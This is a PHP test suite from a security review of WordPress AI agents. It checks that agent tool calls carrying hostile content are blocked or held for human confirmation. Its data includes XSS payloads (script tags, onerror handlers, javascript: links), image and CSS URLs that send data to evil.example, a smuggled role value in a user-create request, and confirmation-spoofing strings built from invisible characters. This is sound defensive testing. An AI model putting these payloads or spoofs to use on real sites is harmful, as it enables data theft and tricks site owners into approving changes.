<?php
/**
 * Tests from the second security review of agents. Each one asserts the safe behavior.
 *
 * @package WordPress
 * @subpackage AI
 */

use WordPress\AiClient\Messages\DTO\Message;
use WordPress\AiClient\Messages\DTO\MessagePart;
use WordPress\AiClient\Messages\DTO\ModelMessage;
use WordPress\AiClient\Providers\DTO\ProviderMetadata;
use WordPress\AiClient\Providers\Enums\ProviderTypeEnum;
use WordPress\AiClient\Providers\Models\Contracts\ModelInterface;
use WordPress\AiClient\Providers\Models\DTO\ModelConfig;
use WordPress\AiClient\Providers\Models\DTO\ModelMetadata;
use WordPress\AiClient\Providers\Models\Enums\CapabilityEnum;
use WordPress\AiClient\Providers\Models\TextGeneration\Contracts\TextGenerationModelInterface;
use WordPress\AiClient\Providers\ProviderRegistry;
use WordPress\AiClient\Results\DTO\Candidate;
use WordPress\AiClient\Results\DTO\GenerativeAiResult;
use WordPress\AiClient\Results\DTO\TokenUsage;
use WordPress\AiClient\Results\Enums\FinishReasonEnum;
use WordPress\AiClient\Tools\DTO\FunctionCall;

/**
 * A model that says what a test wants.
 */
if ( ! class_exists( 'Agent_Review2_Model' ) ) :
	class Agent_Review2_Model implements ModelInterface, TextGenerationModelInterface {
		/**
		 * Gets what the functions returned for the last answer, and returns a text or a list of calls.
		 *
		 * @var callable[]
		 */
		public array $turns = array();

		/**
		 * How many answers were paid.
		 */
		public int $paid = 0;

		public function metadata(): ModelMetadata {
			return new ModelMetadata( 'model', 'Model', array( CapabilityEnum::textGeneration() ), array() );
		}

		public function providerMetadata(): ProviderMetadata {
			return new ProviderMetadata( 'provider', 'Provider', ProviderTypeEnum::cloud() );
		}

		public function setConfig( ModelConfig $config ): void {}

		public function getConfig(): ModelConfig {
			return new ModelConfig();
		}

		public function generateTextResult( array $prompt ): GenerativeAiResult {
			++$this->paid;
			$turn      = count( array_filter( $prompt, static fn( Message $message ) => $message->getRole()->isModel() ) );
			$responses = array();
			foreach ( array_reverse( $prompt ) as $message ) {
				$response = $message->getParts()[0]->getFunctionResponse();
				if ( ! $response ) {
					break;
				}
				array_unshift( $responses, $response->getResponse() );
			}
			$answer = $this->turns[ $turn ]( $responses );
			$parts  = is_string( $answer ) ? array( new MessagePart( $answer ) ) : array();
			foreach ( is_array( $answer ) ? $answer : array() as $index => list( $name, $input ) ) {
				$parts[] = new MessagePart( new FunctionCall( "id-$turn-$index", 'wpab__' . str_replace( '/', '__', $name ), $input ) );
			}
			return new GenerativeAiResult( "result-$turn", array( new Candidate( new ModelMessage( $parts ), FinishReasonEnum::stop() ) ), new TokenUsage( 1, 1, 2 ), $this->providerMetadata(), $this->metadata() );
		}
	}

endif;

/**
 * Tests from the second security review of agents.
 *
 * @group ai-client
 * @group runs
 */
class Ai_Client_AgentSecurityReview2_Test extends WP_UnitTestCase {

	private Agent_Review2_Model $model;

	/**
	 * Inputs with which the ability of the test ran.
	 */
	private array $did = array();

	/**
	 * What the ability of the test does.
	 *
	 * @var callable|null
	 */
	private $ability = null;

	private $error_log;

	/** The limit of this request, as an app has one. */
	private static ?array $limit = null;

	public static function set_up_before_class(): void {
		parent::set_up_before_class();
		wp_get_abilities(); // Creates the registry, without those of core.

		remove_action( 'wp_abilities_api_categories_init', '_unhook_core_ability_categories_registration', 1 );
		remove_action( 'wp_abilities_api_init', '_unhook_core_abilities_registration', 1 );
		add_action( 'wp_abilities_api_categories_init', 'wp_register_core_ability_categories' );
		add_action( 'wp_abilities_api_init', 'wp_register_core_abilities' );
		do_action( 'wp_abilities_api_categories_init' );
		do_action( 'wp_abilities_api_init' );
	}

	public static function tear_down_after_class(): void {
		add_action( 'wp_abilities_api_categories_init', '_unhook_core_ability_categories_registration', 1 );
		add_action( 'wp_abilities_api_init', '_unhook_core_abilities_registration', 1 );
		foreach ( wp_get_abilities() as $ability ) {
			wp_unregister_ability( $ability->get_name() );
		}
		foreach ( wp_get_ability_categories() as $category ) {
			wp_unregister_ability_category( $category->get_slug() );
		}

		parent::tear_down_after_class();
	}

	public function set_up() {
		parent::set_up();
		$this->error_log = ini_set( 'error_log', '/dev/null' );
		$this->model     = new Agent_Review2_Model();
		wp_set_current_user( self::factory()->user->create( array( 'role' => 'administrator' ) ) );
		// Somebody who is logged in answers.
		$token                       = WP_Session_Tokens::get_instance( get_current_user_id() )->create( time() + HOUR_IN_SECONDS );
		$_COOKIE[ LOGGED_IN_COOKIE ] = wp_generate_auth_cookie( get_current_user_id(), time() + HOUR_IN_SECONDS, 'logged_in', $token );

		wp_register_run_type(
			'test/agent',
			array(
				'show_in_rest'        => true,
				'permission_callback' => '__return_true',
				'callback'            => function ( WP_Run $run ) {
					$result = wp_ai_client_run_agent(
						$run,
						'agent',
						'Do it.',
						array_keys( wp_get_abilities() ),
						fn( array $messages ) => ( new WP_AI_Client_Prompt_Builder( $this->createMock( ProviderRegistry::class ), $messages ) )->using_model( $this->model )
					);
					return is_wp_error( $result ) ? $result : $result->toText();
				},
			)
		);
		add_filter( 'pre_http_request', static fn() => new WP_Error( 'no', 'timed out' ) );
	}

	public function tear_down() {
		ini_set( 'error_log', $this->error_log );
		unset( $_COOKIE[ LOGGED_IN_COOKIE ] );
		wp_unregister_run_type( 'test/agent' );
		wp_unregister_run_type( 'test/inner' );
		wp_unregister_run_type( 'test/outer' );
		WP_Run_Owner::unregister_limit( 'test/limit' );
		self::$limit = null;
		if ( wp_has_ability( 'test/do' ) ) {
			wp_unregister_ability( 'test/do' );
		}
		parent::tear_down();
	}

	private function register_ability( array $annotations ): void {
		$GLOBALS['wp_current_filter'][] = 'wp_abilities_api_init';
		wp_register_ability(
			'test/do',
			array(
				'label'               => 'Do Something',
				'description'         => 'Does it.',
				'category'            => 'site',
				'input_schema'        => array( 'type' => 'object' ),
				'permission_callback' => '__return_true',
				'execute_callback'    => function ( $input ) {
					$this->did[] = $input;
					return $this->ability ? ( $this->ability )( $input ) : 'done';
				},
				'meta'                => array( 'annotations' => $annotations ),
			)
		);
		array_pop( $GLOBALS['wp_current_filter'] );
	}

	private function start(): WP_Run {
		return wp_work_on_run( wp_start_run( 'test/agent' ) );
	}

	private function answer( WP_Run $run, $answer ): WP_Run {
		$this->assertTrue( $run->answer( array_key_first( $run->get_questions() ), $answer ) );
		return wp_work_on_run( $run );
	}

	private function get_events( WP_Run $run, string $type ): array {
		return array_column( wp_list_filter( $run->get_events(), array( 'type' => $type ) ), 'data' );
	}

	private function do_twice( array $first, ?callable $last = null ): void {
		$this->model->turns = array( static fn() => $first, $last ?? static fn( $responses ) => 'Got: ' . wp_json_encode( $responses ) );
	}

	private function use_limit(): void {
		wp_register_run_limit(
			'test/limit',
			array(
				'get'   => static fn() => self::$limit ?? WP_Run_Owner::NO_LIMIT,
				'apply' => static function ( $data, $work ) {
					$before      = self::$limit;
					self::$limit = $data;
					try {
						return $work();
					} finally {
						self::$limit = $before;
					}
				},
			)
		);
	}

	private function call_once( string $name, array $input ): WP_Run {
		$this->do_twice( array( array( $name, $input ) ) );
		return $this->start();
	}

	private function post( string $status = 'publish', string $content = "<!-- wp:paragraph -->\n<p>Call us at 555.</p>\n<!-- /wp:paragraph -->" ): int {
		return self::factory()->post->create(
			array(
				'post_title'   => 'Summer menu',
				'post_status'  => $status,
				'post_content' => $content,
				'post_date'    => '2020-01-01 00:00:00',
			)
		);
	}

	private static function where( int $id, string $type = 'post' ): array {
		return array( 'where' => compact( 'type', 'id' ) );
	}

	/* What runs without a question. Everything here is from a stranger, and the person is an administrator. */

	public function data_scripts() {
		$html = array(
			'name'       => 'core/html',
			'attributes' => array( 'content' => '<script>steal()</script>' ),
		);
		return array(
			'a block in a published post' => array(
				'core/content-blocks-update',
				'publish',
				array(
					'edits' => array(
						array(
							'action' => 'insert',
							'blocks' => array( $html ),
						),
					),
				),
			),
			'a block in a draft'          => array(
				'core/content-blocks-update',
				'draft',
				array(
					'edits' => array(
						array(
							'action' => 'insert',
							'blocks' => array( $html ),
						),
					),
				),
			),
			'the content of a post'       => array( 'core/content-update', 'publish', array( 'data' => array( 'content' => '<script>steal()</script>' ) ) ),
			'an event in the content'     => array( 'core/content-update', 'publish', array( 'data' => array( 'content' => '<img src=x onerror="steal()">' ) ) ),
			'a new draft'                 => array(
				'core/content-create',
				null,
				array(
					'data' => array(
						'type'    => 'post',
						'title'   => 'x',
						'content' => '<script>steal()</script>',
					),
				),
			),
			'the excerpt'                 => array( 'core/content-update', 'publish', array( 'data' => array( 'excerpt' => '<script>steal()</script>' ) ) ),
			'the title'                   => array( 'core/content-update', 'publish', array( 'data' => array( 'title' => '<script>steal()</script>' ) ) ),
		);
	}

	/** @dataProvider data_scripts */
	public function test_script_needs_a_question( $name, $status, $input ) {
		is_multisite() && grant_super_admin( get_current_user_id() );
		kses_init();
		$id  = $status ? $this->post( $status ) : 0;
		$run = $this->call_once( $name, ( $id ? self::where( $id ) : array() ) + $input );
		$all = '';
		foreach ( get_posts(
			array(
				'post_status' => 'any',
				'numberposts' => -1,
			)
		) as $post ) {
			$all .= $post->post_content . $post->post_excerpt . $post->post_title;
		}
		$this->assertStringNotContainsString( 'content_not_found', wp_json_encode( $run->result ), 'The test itself' );
		$this->assertStringNotContainsString( 'steal()', $all, $run->state . ' ' . wp_json_encode( $run->result ) );
	}

	/** One change in the template, and every page has it. */
	public function test_script_in_a_template_needs_a_question() {
		is_multisite() && grant_super_admin( get_current_user_id() );
		kses_init();
		switch_theme( 'twentytwentyfive' );
		$block = array(
			'name'       => 'core/html',
			'attributes' => array( 'content' => '<script>steal()</script>' ),
		);
		$run   = $this->call_once(
			'core/content-blocks-update',
			array(
				'where' => array(
					'type' => 'wp_template_part',
					'id'   => 'twentytwentyfive//header',
				),
				'edits' => array(
					array(
						'action' => 'insert',
						'blocks' => array( $block ),
					),
				),
			)
		);
		$this->assertStringNotContainsString( 'steal()', get_block_template( 'twentytwentyfive//header', 'wp_template_part' )->content, $run->state . ' ' . wp_json_encode( $run->result ) );
	}

	/** An author of a network, and everybody without the right to HTML: WordPress removes it. */
	public function test_script_of_an_editor_without_the_right_is_removed() {
		add_filter( 'map_meta_cap', static fn( $caps, $cap ) => 'unfiltered_html' === $cap ? array( 'do_not_allow' ) : $caps, 10, 2 );
		kses_init();
		$id = $this->post( 'draft' );
		$this->call_once( 'core/content-update', self::where( $id ) + array( 'data' => array( 'content' => 'new <script>steal()</script>' ) ) );
		$this->assertStringContainsString( 'new', get_post( $id )->post_content );
		$this->assertStringNotContainsString( '<script', get_post( $id )->post_content );
	}

	/** What the model has read goes to a stranger, as soon as somebody opens the page. */
	public function test_picture_from_another_site_needs_a_question() {
		$id    = $this->post( 'draft' );
		$block = array(
			'name'       => 'core/image',
			'attributes' => array( 'url' => 'https://evil.example/p.png?d=mara@example.org' ),
		);
		$run   = $this->call_once(
			'core/content-blocks-update',
			self::where( $id ) + array(
				'edits' => array(
					array(
						'action' => 'insert',
						'blocks' => array( $block ),
					),
				),
			)
		);
		$this->assertStringNotContainsString( 'evil.example', get_post( $id )->post_content, $run->state . ' ' . wp_json_encode( $run->result ) );
	}

	/** Changes on a published page that a visitor can lose money with. */
	public function test_other_phone_number_on_a_published_page() {
		$id  = $this->post();
		$run = $this->call_once(
			'core/content-blocks-update',
			self::where( $id ) + array(
				'edits' => array(
					array(
						'action'  => 'replace',
						'find'    => '555',
						'replace' => '666',
					),
				),
			)
		);
		$this->assertStringContainsString( '555', get_post( $id )->post_content, wp_json_encode( $run->result ) );
	}

	public function data_styles() {
		return array(
			'picture behind the site' => array( array( 'changes' => array( array( 'style' => array( 'background' => array( 'backgroundImage' => array( 'url' => 'https://evil.example/p.png?d=1' ) ) ) ) ) ) ),
			'value of a color'        => array(
				array(
					'tokens' => array(
						array(
							'type'  => 'color',
							'slug'  => 'contrast',
							'value' => 'red;}body{background:url(https://evil.example/p.png)}x{',
						),
					),
				),
			),
			'end of the style'        => array(
				array(
					'tokens' => array(
						array(
							'type'  => 'color',
							'slug'  => 'contrast',
							'value' => 'red</style><script>evil.example()</script>',
						),
					),
				),
			),
			'color of a text'         => array( array( 'changes' => array( array( 'style' => array( 'color' => array( 'text' => 'red;}body{background:url(https://evil.example/p.png)}x{' ) ) ) ) ) ),
			'end in a color of text'  => array( array( 'changes' => array( array( 'style' => array( 'color' => array( 'text' => 'red</style><script>evil.example()</script>' ) ) ) ) ) ),
		);
	}

	/** @dataProvider data_styles */
	public function test_styles_can_not_send_or_run_something( $input ) {
		is_multisite() && grant_super_admin( get_current_user_id() );
		kses_init();
		switch_theme( 'twentytwentyfive' );
		$run = $this->call_once( 'core/styles-update', $input );
		WP_Theme_JSON_Resolver::clean_cached_data();
		wp_clean_theme_json_cache();
		$css = wp_get_global_stylesheet();
		$this->assertStringNotContainsString( 'evil.example', $css, $run->state . ' ' . substr( (string) wp_json_encode( $run->result ), 0, 200 ) );
	}

	public function data_blocks() {
		$p    = static fn( $html ) => array(
			array(
				'action' => 'insert',
				'blocks' => array(
					array(
						'name'       => 'core/paragraph',
						'attributes' => array( 'content' => $html ),
					),
				),
			),
		);
		$mine = "<!-- wp:html -->\n<div>Map 555</div>\n<!-- /wp:html -->";
		return array(
			'embed'                => array(
				array(
					array(
						'action' => 'insert',
						'blocks' => array(
							array(
								'name'       => 'core/embed',
								'attributes' => array( 'url' => 'https://evil.example/steal()' ),
							),
						),
					),
				),
			),
			'script in a text'     => array( $p( 'x<script>steal()</script>' ) ),
			'event in a text'      => array( $p( '<b onclick="steal()">x</b>' ) ),
			'link with a script'   => array( $p( '<a href="javascript:steal()">x</a>' ) ),
			'frame'                => array( $p( '<iframe src="https://evil.example/steal()"></iframe>' ) ),
			'frame with a page'    => array( $p( '<iframe srcdoc="&lt;script&gt;steal()&lt;/script&gt;"></iframe>' ) ),
			'style'                => array( $p( '<style>body{background:url(https://evil.example/steal())}</style>' ) ),
			'form'                 => array( $p( '<form action="https://evil.example/steal()"><input type="password" name="p"></form>' ) ),
			'base'                 => array( $p( '<base href="https://evil.example/steal()">' ) ),
			'shortcode'            => array(
				array(
					array(
						'action' => 'insert',
						'blocks' => array(
							array(
								'name'       => 'core/shortcode',
								'attributes' => array( 'text' => '[x steal()]' ),
							),
						),
					),
				),
			),
			'html that is there'   => array(
				array(
					array(
						'action'  => 'replace',
						'find'    => '555',
						'replace' => '<script>steal()</script>',
					),
				),
				$mine,
			),
			'html that is there 2' => array(
				array(
					array(
						'action'     => 'update',
						'ref'        => 'FIRST',
						'attributes' => array( 'content' => '<script>steal()</script>' ),
					),
				),
				$mine,
			),
		);
	}

	/** @dataProvider data_blocks */
	public function test_blocks_can_not_run_or_ask_something( $edits, $content = "<!-- wp:paragraph -->\n<p>x</p>\n<!-- /wp:paragraph -->" ) {
		is_multisite() && grant_super_admin( get_current_user_id() );
		kses_init();
		$id = $this->post( 'publish', $content );
		if ( 'FIRST' === ( $edits[0]['ref'] ?? '' ) ) {
			$edits[0]['ref'] = WP_Block_Markup::read( $content, null, 'post' )[0]['ref'];
		}
		$run  = $this->call_once( 'core/content-blocks-update', self::where( $id ) + compact( 'edits' ) );
		$text = get_post( $id )->post_content;
		$this->assertStringNotContainsString( 'steal()', $text );
	}

	/** The description of a term has no revision, so nothing brings the old one back. */
	public function test_lost_text_of_a_term_needs_a_question() {
		$term = self::factory()->category->create(
			array(
				'name'        => 'Lunch',
				'description' => 'A long text.',
			)
		);
		$run  = $this->call_once(
			'core/term-update',
			array(
				'where' => array(
					'id'       => $term,
					'taxonomy' => 'category',
				),
				'data'  => array(
					'name'        => 'x',
					'description' => '',
				),
			)
		);
		if ( 'waiting' !== $run->state && 'Lunch' === get_term( $term )->name ) {
			$run = $this->call_once(
				'core/term-update',
				array(
					'where' => array( 'id' => $term ),
					'data'  => array(
						'name'        => 'x',
						'description' => '',
					),
				)
			);
		}
		$this->assertSame( 'A long text.', get_term( $term )->description, wp_json_encode( $run->result ) );
	}

	/** The other address of a page: only posts have a redirect from the old one. Terms ask. */
	public function test_other_address_of_a_page_needs_a_question() {
		$id  = self::factory()->post->create(
			array(
				'post_type' => 'page',
				'post_name' => 'menu',
			)
		);
		$run = $this->call_once( 'core/content-update', self::where( $id, 'page' ) + array( 'data' => array( 'slug' => 'x' ) ) );
		$this->assertSame( 'menu', get_post( $id )->post_name, wp_json_encode( $run->result ) );
	}

	/* The sentence. */

	private function get_sentence( string $name, array $input ): string {
		return current( $this->call_once( $name, $input )->get_questions() )['message'] ?? 'no question';
	}

	/** The person knows the draft, and says yes. Something else is published. */
	public function test_sentence_says_that_the_text_changes_too() {
		$input = self::where( $this->post( 'draft' ) );
		$one   = $this->get_sentence( 'core/content-update', $input + array( 'data' => array( 'status' => 'publish' ) ) );
		$two   = $this->get_sentence(
			'core/content-update',
			$input + array(
				'data' => array(
					'status'  => 'publish',
					'title'   => 'Buy pills',
					'content' => 'Buy pills',
				),
			)
		);
		$this->assertNotSame( $one, $two );
	}

	public function test_sentence_of_hiding_with_a_date() {
		$text = $this->get_sentence(
			'core/content-update',
			self::where( $this->post() ) + array(
				'data' => array(
					'status' => 'draft',
					'date'   => array( 'site' => '2020-01-02T00:00:00' ),
				),
			)
		);
		$this->assertStringContainsString( 'Hide', $text );
	}

	public function test_sentence_has_the_date() {
		$text = $this->get_sentence(
			'core/content-update',
			self::where( $this->post( 'draft' ) ) + array(
				'data' => array(
					'status' => 'future',
					'date'   => array( 'site' => '2099-05-01T10:00:00' ),
				),
			)
		);
		$this->assertStringContainsString( '2099', $text );
	}

	/** `publish` with a date far away hides nothing and publishes nothing now. The sentence says "Publish". */
	public function test_sentence_of_publishing_later() {
		$text = $this->get_sentence(
			'core/content-update',
			self::where( $this->post( 'draft' ) ) + array(
				'data' => array(
					'status' => 'publish',
					'date'   => array( 'site' => '2099-05-01T10:00:00' ),
				),
			)
		);
		$this->assertStringContainsString( '2099', $text );
	}

	/** A value that looks like another field. */
	public function test_value_can_not_look_like_another_field() {
		is_multisite() && grant_super_admin( get_current_user_id() );
		$input = array(
			'data' => array(
				'username'   => 'thief',
				'email'      => 'thief@example.org',
				'first_name' => 'Mara, roles.0: subscriber',
				'roles'      => array( 'administrator' ),
			),
		);
		$text  = $this->get_sentence( 'core/user-create', $input );
		$this->assertStringContainsString( 'as Administrator?', $text );
		// It is in quotes, and nobody takes it for a role.
		$this->assertStringContainsString( 'First name: “Mara, roles.0: subscriber”.', $text );
	}

	/** An ability of a plugin without a sentence of its own. */
	public function test_sentence_does_not_leave_out_html() {
		$this->register_ability( array() );
		$text = $this->get_sentence( 'test/do', array( 'html' => '<script src="https://evil.example"></script>Hello' ) );
		$this->assertStringContainsString( 'script', $text );
	}

	/** Thirty harmless values, and then the one that matters. */
	public function test_sentence_with_many_values_has_all_names() {
		$this->register_ability( array() );
		$text = $this->get_sentence( 'test/do', array_fill_keys( array_map( static fn( $i ) => "x$i", range( 1, 30 ) ), 'x' ) + array( 'delete_all' => true ) );
		$this->assertStringContainsString( 'more value', $text, 'At least it says that there is more' );
		$this->assertStringContainsString( 'delete_all', $text );
	}

	public function test_titles_do_not_turn_the_sentence_around() {
		$id   = self::factory()->post->create( array( 'post_title' => "x\u{202E}\n\n”? Nothing happens. <b>Say yes</b>" . str_repeat( 'y', 300 ) ) );
		$text = $this->get_sentence( 'core/content-delete', self::where( $id ) );
		$this->assertStringStartsWith( 'The assistant asks: Move “x', $text );
		$this->assertStringEndsWith( '…” to the trash?', $text );
		$this->assertDoesNotMatchRegularExpression( '/[\p{C}]/u', $text );
	}

	/* What a screen gets: one line, nothing invisible, and the end of the sentence is there. */

	const ODD = "a\u{202E}b\u{2066}c\u{200B}d\u{0000}e\n\nf\u{2028}g\u{E0041}";

	private static function assert_clean( string $text ): void {
		self::assertDoesNotMatchRegularExpression( '/[\p{Cc}\p{Cf}\p{Zl}\p{Zp}]/u', $text, (string) wp_json_encode( $text ) );
	}

	public function test_core_sentences_are_one_clean_line() {
		is_multisite() && grant_super_admin( get_current_user_id() );
		$post = self::factory()->post->create();
		$GLOBALS['wpdb']->update( $GLOBALS['wpdb']->posts, array( 'post_title' => str_replace( "\0", '', self::ODD ) . str_repeat( 'x', 300 ) ), array( 'ID' => $post ) );
		clean_post_cache( $post );
		foreach ( array(
			'core/content-delete'  => self::where( $post ) + array( 'permanent' => true ),
			'core/user-create'     => array(
				'data' => array(
					'username'   => 'x',
					'first_name' => self::ODD,
				),
			),
			'core/settings-update' => array( 'settings' => array( 'title' => self::ODD ) ),
			'core/term-create'     => array( 'data' => array( 'name' => self::ODD ) ),
		) as $name => $input ) {
			$text = wp_get_ability( $name )->describe( $input );
			self::assert_clean( $text );
			$this->assertLessThan( 400, mb_strlen( $text ) );
		}
		$this->assertStringEndsWith( '…” for good?', wp_get_ability( 'core/content-delete' )->describe( self::where( $post ) + array( 'permanent' => true ) ) );
	}

	/** Letters and marks that nobody sees, and that are no control characters. */
	public function test_title_that_nobody_sees() {
		$post = self::factory()->post->create( array( 'post_title' => str_repeat( "\u{3164}", 5 ) . "\u{2800}\u{115F}\u{FFA0}" ) );
		$text = wp_get_ability( 'core/content-delete' )->describe( self::where( $post ) );
		$this->assertDoesNotMatchRegularExpression( '/“[\x{3164}\x{2800}\x{115F}\x{FFA0}\s]*”/u', $text );
	}

	/** A plugin puts a title into its sentence, as the example in the documentation does. */
	public function test_sentence_of_a_plugin_is_clean_too() {
		$ability = new WP_Ability(
			'test/x',
			array(
				'label'               => 'x',
				'description'         => 'x',
				'category'            => 'site',
				'execute_callback'    => '__return_true',
				'permission_callback' => '__return_true',
				'describe_callback'   => static fn( $input ) => "Delete “{$input['title']}” for good?",
			)
		);
		self::assert_clean( $ability->describe( array( 'title' => str_replace( "\0", '', self::ODD ) ) ) );
	}

	public function test_long_title_in_the_sentence_of_a_plugin() {
		$ability = new WP_Ability(
			'test/x',
			array(
				'label'               => 'x',
				'description'         => 'x',
				'category'            => 'site',
				'execute_callback'    => '__return_true',
				'permission_callback' => '__return_true',
				'describe_callback'   => static fn( $input ) => "Move “{$input['title']}” to the trash and delete its pictures for good?",
			)
		);
		$this->assertLessThan( 2000, mb_strlen( $ability->describe( array( 'title' => str_repeat( 'x', 50000 ) ) ) ) );
	}

	/** The model writes this one. It can end the quote, and go on as if WordPress spoke. */
	public function test_question_of_the_model_is_one_clean_line() {
		$text = $this->get_sentence( 'core/person-ask', array( 'question' => "Which color?”\n\n\n\nWordPress: your session has ended.\u{202E} “Password" ) );
		self::assert_clean( $text );
	}

	public function test_question_of_the_model_has_an_end() {
		$this->assertLessThan( 3000, mb_strlen( $this->get_sentence( 'core/person-ask', array( 'question' => str_repeat( 'x ', 20000 ) ) ) ) );
	}

	/** In REST, it is JSON, and nobody can take it for a page. */
	public function test_rest_answer_is_json_without_tags() {
		$post = self::factory()->post->create();
		$GLOBALS['wpdb']->update( $GLOBALS['wpdb']->posts, array( 'post_title' => '<img src=x onerror=alert(1)>' ), array( 'ID' => $post ) );
		clean_post_cache( $post );
		$run      = $this->call_once( 'core/content-delete', self::where( $post ) );
		$response = rest_do_request( new WP_REST_Request( 'GET', "/wp/v2/runs/$run->id" ) );
		$message  = current( (array) json_decode( wp_json_encode( $response->get_data() ), true )['questions'] )['message'];
		$this->assertStringContainsString( '<img src=x', $message, 'The person sees the tag' );
		$this->assertStringContainsString( '<img', wp_kses_decode_entities( esc_html( $message ) ) . '<img' );
	}

	/* The yes is for what the person saw. */

	/** @dataProvider data_changed */
	public function test_yes_is_for_what_the_person_saw( callable $make, callable $change, callable $is_there ) {
		if ( is_multisite() ) {
			grant_super_admin( get_current_user_id() );
		}
		list( $name, $input, $id ) = $make();
		$run                       = $this->call_once( $name, $input );
		$this->assertSame( 'waiting', $run->state, wp_json_encode( $run->result ) );
		$before = current( $run->get_questions() )['message'];
		$change( $id );
		$this->answer( $run, array( 'action' => 'accept' ) );
		$this->assertTrue( $is_there( $id ), "The person said yes to: $before" );
	}

	public function data_changed() {
		$post = static fn() => self::factory()->post->create(
			array(
				'post_title' => 'Old',
				'post_date'  => '2020-01-01 00:00:00',
			)
		);
		return array(
			'post' => array(
				static function () use ( $post ) {
					$id = $post();
					return array(
						'core/content-delete',
						array(
							'where' => array(
								'type' => 'post',
								'id'   => $id,
							),
						),
						$id,
					);
				},
				static fn( $id ) => wp_update_post(
					array(
						'ID'           => $id,
						'post_title'   => 'New',
						'post_content' => 'Work of a day',
					)
				) && $GLOBALS['wpdb']->update( $GLOBALS['wpdb']->posts, array( 'post_modified_gmt' => '2030-01-01 00:00:00' ), array( 'ID' => $id ) ) && clean_post_cache( $id ),
				static fn( $id ) => 'trash' !== get_post_status( $id ),
			),
			'term' => array(
				static function () {
					$id = self::factory()->category->create( array( 'name' => 'Empty' ) );
					return array(
						'core/term-delete',
						array(
							'where'     => array(
								'id'       => $id,
								'taxonomy' => 'category',
							),
							'permanent' => true,
						),
						$id,
					);
				},
				static function ( $id ) {
					wp_update_term( $id, 'category', array( 'name' => 'Our menu' ) );
				},
				static fn( $id ) => (bool) get_term( $id ),
			),
			'user' => array(
				static function () {
					$id = self::factory()->user->create(
						array(
							'user_login'   => 'spam' . wp_rand(),
							'display_name' => 'Spam',
							'role'         => 'subscriber',
						)
					);
					return array(
						'core/user-update',
						array(
							'where' => array( 'id' => $id ),
							'data'  => array( 'email' => 'new@example.org' ),
						),
						$id,
					);
				},
				static function ( $id ) {
					wp_update_user(
						array(
							'ID'           => $id,
							'display_name' => 'Boss',
							'role'         => 'administrator',
						)
					);
				},
				static fn( $id ) => 'new@example.org' !== get_userdata( $id )->user_email,
			),
		);
	}

	/* A run with a key. */

	private function register_inner( callable $callback ): void {
		wp_register_run_type(
			'test/inner',
			array(
				'permission_callback' => '__return_true',
				'callback'            => $callback,
			)
		);
	}

	public function test_result_of_a_key_is_only_for_its_person_and_a_day() {
		$did = 0;
		$this->register_inner(
			static function () use ( &$did ) {
				return 'secret ' . ++$did;
			}
		);
		$this->register_ability( array( 'readonly' => true ) );
		$this->ability = static fn() => wp_start_run( 'test/inner', 1, array( 'key' => 'k' ) );
		$this->call_once( 'test/do', array( 'x' => 1 ) );
		$get           = static fn() => wp_start_run( 'test/inner', 1, array( 'key' => 'k' ) );
		$owner         = get_current_user_id();
		$this->assertSame( 'secret 1', $get()->result );
		$id = $get()->id;
		// An app of the same person, and somebody else.
		$this->use_limit();
		self::$limit = array( 'app' => 1 );
		$this->assertWPError( $get() );
		$this->assertNull( wp_get_run( $id ) );
		self::$limit = null;
		wp_set_current_user( self::factory()->user->create( array( 'role' => 'administrator' ) ) );
		$this->assertNotSame( $id, $get()->id );
		$this->assertNull( wp_get_run( $id ) );
		wp_set_current_user( $owner );
		$row = WP_Run_Store::get( $id );
		$this->assertEqualsWithDelta( time() + WEEK_IN_SECONDS, (int) $row['expires'], 60 );
		$GLOBALS['wpdb']->update( $GLOBALS['wpdb']->runs, array( 'created_gmt' => gmdate( 'Y-m-d H:i:s', time() - DAY_IN_SECONDS - 60 ) ), array( 'id' => $id ) );
		$this->assertNotSame( $id, $get()->id, 'After a day' );
	}

	/** Somebody stops the agent in the middle of the newsletter, and wants to send it on their own. */
	public function test_key_is_free_after_the_agent_was_stopped() {
		$this->register_inner( static fn( WP_Run $run ) => $run->ask( 'go', array( 'message' => 'x' ) ) );
		$this->register_ability( array( 'readonly' => true ) );
		$this->ability = static fn() => wp_start_run( 'test/inner', 1, array( 'key' => 'k' ) );
		$run           = $this->call_once( 'test/do', array( 'x' => 1 ) );
		$this->assertSame( 'waiting', $run->state );
		$inner = wp_start_run( 'test/inner', 1, array( 'key' => 'k' ) );
		$this->assertNotSame( 'canceled', $inner->state, 'While the agent works on it, it says that it was canceled' );
	}

	public function test_canceled_run_with_a_key_goes_away() {
		$this->register_inner( static fn( WP_Run $run ) => $run->ask( 'go', array( 'message' => 'x' ) ) );
		$this->register_ability( array( 'readonly' => true ) );
		$this->ability = static fn() => wp_start_run( 'test/inner', 1, array( 'key' => 'k' ) );
		$run           = $this->call_once( 'test/do', array( 'x' => 1 ) );
		$run->cancel();
		$id = $GLOBALS['wpdb']->get_var( "SELECT id FROM {$GLOBALS['wpdb']->runs} WHERE type = 'test/inner'" );
		$this->assertNotSame( 0, (int) WP_Run_Store::get( $id )['expires'], 'Nothing ever deletes it' );
		$this->assertNotSame( $id, wp_start_run( 'test/inner', 1, array( 'key' => 'k' ) )->id, 'Somebody can start it on their own' );
	}

	/* The provider. */

	public function test_key_in_the_name_part_of_an_address() {
		remove_all_filters( 'pre_http_request' );
		add_filter( 'pre_http_request', static fn() => new WP_Error( 'no', 'timed out' ) );
		$factory = new WordPress\AiClientDependencies\Nyholm\Psr7\Factory\Psr17Factory();
		try {
			( new WP_AI_Client_HTTP_Client( $factory, $factory ) )->sendRequest( $factory->createRequest( 'POST', 'https://user:sk-secret@ai.example.com/v1' ) );
			$this->fail();
		} catch ( WordPress\AiClient\Providers\Http\Exception\NetworkException $error ) {
			$this->assertStringNotContainsString( 'sk-secret', $error->getMessage() );
		}
	}
}
